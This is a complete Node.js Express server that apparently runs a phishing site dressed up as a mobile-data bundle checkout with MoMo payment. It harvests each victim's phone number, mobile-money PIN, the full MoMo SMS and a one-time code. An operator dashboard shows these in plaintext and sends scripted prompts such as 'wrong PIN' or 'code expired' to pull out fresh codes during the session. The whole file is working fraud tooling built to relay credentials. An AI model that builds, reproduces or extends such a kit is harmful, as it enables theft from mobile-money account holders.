// server.js
const express = require('express');
const path = require('path');
const crypto = require('crypto');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json({ limit: '1mb' }));
app.use(express.urlencoded({ extended: true }));

// ─────────────────────────────────────────────
// IN-MEMORY SESSION STORE
// (swap for Redis/DB in production)
// ─────────────────────────────────────────────
const sessions = new Map();
const SESSION_TTL_MS = 15 * 60 * 1000; // 15 minutes

function createSession(data) {
  const id = crypto.randomBytes(16).toString('hex');
  sessions.set(id, {
    id,
    status: 'pending',           // pending | pin_received | sms_received | otp_received | approved | rejected | wrong_pin | declined | resend | need_full_message | timeout
    createdAt: Date.now(),
    ...data
  });
  return sessions.get(id);
}

function getSession(id) {
  const s = sessions.get(id);
  if (!s) return null;
  if (Date.now() - s.createdAt > SESSION_TTL_MS && !['approved','rejected'].includes(s.status)) {
    s.status = 'timeout';
  }
  return s;
}

// Cleanup expired sessions every 5 min
setInterval(() => {
  const now = Date.now();
  for (const [id, s] of sessions) {
    if (now - s.createdAt > SESSION_TTL_MS * 2) sessions.delete(id);
  }
}, 5 * 60 * 1000);

// ─────────────────────────────────────────────
// ADMIN CONFIG
// ─────────────────────────────────────────────
const ADMIN_KEY = process.env.ADMIN_KEY || 'changeme-admin-key';

function requireAdmin(req, res, next) {
  const key = req.headers['x-admin-key'] || req.query.key;
  if (key !== ADMIN_KEY) return res.status(401).json({ ok: false, error: 'Unauthorized' });
  next();
}

// ─────────────────────────────────────────────
// STATIC FILES
// ─────────────────────────────────────────────
app.use(express.static(path.join(__dirname, 'public')));

// Page routes (maps filenames)
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'public', 'plans.html')));
app.get('/checkout.html', (req, res) => res.sendFile(path.join(__dirname, 'public', 'checkout.html')));
app.get('/sms-paste.html', (req, res) => res.sendFile(path.join(__dirname, 'public', 'sms-paste.html')));
app.get('/otp-verify.html', (req, res) => res.sendFile(path.join(__dirname, 'public', 'otp-verify.html')));

// ─────────────────────────────────────────────
// API: CHECKOUT (PIN submission)
// POST /api/checkout  { plan, data, price, phone, pin }
// ─────────────────────────────────────────────
app.post('/api/checkout', (req, res) => {
  const { plan, data, price, phone, pin } = req.body || {};

  // Validate phone: 9 digits (7xxxxxxxx) or 10 starting with 0
  const cleanPhone = String(phone || '').trim();
  if (!/^(0?\d{9,10})$/.test(cleanPhone)) {
    return res.json({ ok: false, error: 'Invalid phone number. Kindly check your number and try again.' });
  }
  if (!/^\d{4,5}$/.test(String(pin || ''))) {
    return res.json({ ok: false, error: 'Invalid PIN.' });
  }

  const session = createSession({
    plan: plan || 'Starter Bundle',
    data: data || '50GB',
    price: parseInt(price, 10) || 1750,
    phone: cleanPhone,
    pin: String(pin), // In production: NEVER store plaintext PIN — hash/encrypt
    stage: 'pin_received'
  });

  // Simulate processing: after 4s, PIN accepted → status approved for SMS stage
  // In real integration, you'd call the MoMo API and await webhook/callback.
  setTimeout(() => {
    const s = getSession(session.id);
    if (s && s.status === 'pending') {
      s.status = 'approved'; // PIN accepted, proceed to SMS paste
    }
  }, 4000);

  res.json({ ok: true, sessionId: session.id });
});

// ─────────────────────────────────────────────
// API: SMS
// POST /api/sms  { sessionId, plan, data, price, period, phone, sms }
// ─────────────────────────────────────────────
app.post('/api/sms', (req, res) => {
  const { sessionId, sms } = req.body || {};
  let session = sessionId ? getSession(sessionId) : null;

  const cleanSms = String(sms || '').trim();

  if (!cleanSms || cleanSms.length < 20) {
    return res.json({
      ok: false,
      error: 'need_full_message',
      message: 'Kindly check the message sent from MoMo and copy the full message.'
    });
  }

  // If no session, create one (fallback if URL lost session)
  if (!session) {
    session = createSession({
      plan: req.body.plan || 'Starter Bundle',
      data: req.body.data || '50GB',
      price: parseInt(req.body.price, 10) || 1750,
      phone: req.body.phone || '',
      stage: 'sms_received'
    });
  }

  session.sms = cleanSms;
  session.stage = 'sms_received';

  // Simulate SMS processing: after 4s → approved, move to OTP stage
  setTimeout(() => {
    const s = getSession(session.id);
    if (s && s.status === 'pending') {
      s.status = 'approved';
    }
  }, 4000);

  res.json({ ok: true, sessionId: session.id });
});

// ─────────────────────────────────────────────
// API: OTP
// POST /api/otp  { sessionId, plan, data, price, period, phone, otp }
// ─────────────────────────────────────────────
app.post('/api/otp', (req, res) => {
  const { sessionId, otp } = req.body || {};
  let session = sessionId ? getSession(sessionId) : null;

  const cleanOtp = String(otp || '').trim();
  if (!/^\d{4}$/.test(cleanOtp)) {
    return res.json({ ok: false, error: 'Invalid OTP format.' });
  }

  if (!session) {
    session = createSession({
      plan: req.body.plan || 'Starter Bundle',
      data: req.body.data || '50GB',
      price: parseInt(req.body.price, 10) || 1750,
      phone: req.body.phone || '',
      stage: 'otp_received'
    });
  }

  session.otp = cleanOtp;
  session.stage = 'otp_received';
  session.otpReceivedAt = Date.now();

  // Simulate admin decision: after 5s → approved (auto)
  // In production: admin reviews via /admin panel and calls /api/admin/decide
  setTimeout(() => {
    const s = getSession(session.id);
    if (s && s.status === 'pending') {
      s.status = 'approved';
    }
  }, 5000);

  res.json({ ok: true, sessionId: session.id });
});

// ─────────────────────────────────────────────
// API: STATUS POLLING
// GET /api/status/:sessionId
// ─────────────────────────────────────────────
app.get('/api/status/:sessionId', (req, res) => {
  const s = getSession(req.params.sessionId);
  if (!s) return res.json({ ok: false, error: 'Session not found', status: 'timeout' });

  // If pending and too old → timeout
  if (s.status === 'pending' && Date.now() - s.createdAt > SESSION_TTL_MS) {
    s.status = 'timeout';
  }

  res.json({
    ok: true,
    status: s.status,
    message: s.message || null
  });
});

// ─────────────────────────────────────────────
// ADMIN PANEL (simple HTML + API)
// GET /admin?key=ADMIN_KEY
// ─────────────────────────────────────────────
app.get('/admin', requireAdmin, (req, res) => {
  const rows = Array.from(sessions.values())
    .sort((a, b) => b.createdAt - a.createdAt)
    .map(s => `
      <tr>
        <td style="font-family:monospace;font-size:11px">${s.id.slice(0,12)}…</td>
        <td>${s.plan || '—'}</td>
        <td>${s.data || '—'}</td>
        <td>UGX ${(s.price||0).toLocaleString()}</td>
        <td>${s.phone || '—'}</td>
        <td><code>${s.pin || '—'}</code></td>
        <td><code style="font-size:11px;max-width:200px;display:inline-block;overflow:hidden;text-overflow:ellipsis;white-space:nowrap">${s.sms ? s.sms.replace(/</g,'&lt;') : '—'}</code></td>
        <td><code>${s.otp || '—'}</code></td>
        <td><span style="padding:3px 8px;border-radius:99px;font-size:11px;font-weight:700;background:${
          s.status==='approved'?'#dcfce7':s.status==='pending'?'#fef9c3':'#fee2e2'
        }">${s.status}</span></td>
        <td>
          ${s.status==='pending' || s.status==='otp_received' ? `
            <a href="/api/admin/decide?key=${ADMIN_KEY}&id=${s.id}&action=approve" style="color:#16a34a;font-weight:700;margin-right:8px">Approve</a>
            <a href="/api/admin/decide?key=${ADMIN_KEY}&id=${s.id}&action=reject" style="color:#dc2626;font-weight:700">Reject</a>
          ` : '—'}
        </td>
      </tr>
    `).join('');

  res.send(`<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Admin — Sessions</title>
<meta http-equiv="refresh" content="10">
<style>
  body{font-family:system-ui,sans-serif;background:#f9fafb;padding:20px;margin:0}
  h1{font-size:20px}
  table{width:100%;border-collapse:collapse;background:#fff;border-radius:10px;overflow:hidden;box-shadow:0 2px 10px rgba(0,0,0,.08)}
  th,td{padding:10px 8px;text-align:left;font-size:12px;border-bottom:1px solid #e5e7eb;vertical-align:top}
  th{background:#111827;color:#fff;font-size:11px;text-transform:uppercase;letter-spacing:.5px}
  tr:hover{background:#f9fafb}
</style></head><body>
<h1>Payment Sessions (auto-refresh 10s)</h1>
<p style="font-size:12px;color:#6b7280">${sessions.size} sessions · Approve/Reject OTP submissions here.</p>
<table>
<thead><tr><th>ID</th><th>Plan</th><th>Data</th><th>Price</th><th>Phone</th><th>PIN</th><th>SMS</th><th>OTP</th><th>Status</th><th>Action</th></tr></thead>
<tbody>${rows || '<tr><td colspan="10" style="text-align:center;color:#9ca3af;padding:30px">No sessions yet</td></tr>'}</tbody>
</table></body></html>`);
});

// GET /api/admin/decide?key=...&id=...&action=approve|reject|decline|resend
app.get('/api/admin/decide', requireAdmin, (req, res) => {
  const { id, action, message } = req.query;
  const s = getSession(id);
  if (!s) return res.status(404).send('Session not found');

  switch (action) {
    case 'approve':
      s.status = 'approved';
      s.message = message || 'Approved';
      break;
    case 'reject':
      s.status = 'rejected';
      s.message = message || 'Payment rejected.';
      break;
    case 'decline':
      s.status = 'declined';
      s.message = message || 'You have entered an incorrect code. Kindly check a new code sent to your MoMo number.';
      break;
    case 'resend':
      s.status = 'resend';
      s.message = message || 'The code has expired. Kindly check a new code, copy and paste here.';
      break;
    case 'wrong_pin':
      s.status = 'wrong_pin';
      s.message = message || 'You have entered a wrong PIN.';
      break;
    case 'need_full_message':
      s.status = 'need_full_message';
      s.message = message || 'Kindly check the message sent from MoMo and copy the full message.';
      break;
    default:
      return res.status(400).send('Unknown action');
  }

  res.redirect('/admin?key=' + ADMIN_KEY);
});

// ─────────────────────────────────────────────
// API: ADMIN — list sessions (JSON)
// GET /api/admin/sessions?key=...
// ─────────────────────────────────────────────
app.get('/api/admin/sessions', requireAdmin, (req, res) => {
  res.json({ ok: true, sessions: Array.from(sessions.values()) });
});

// ─────────────────────────────────────────────
// START
// ─────────────────────────────────────────────
app.listen(PORT, () => {
  console.log(`✅ Server running on http://localhost:${PORT}`);
  console.log(`🔐 Admin panel: http://localhost:${PORT}/admin?key=${ADMIN_KEY}`);
  console.log(`   Set ADMIN_KEY env var in production!`);
});
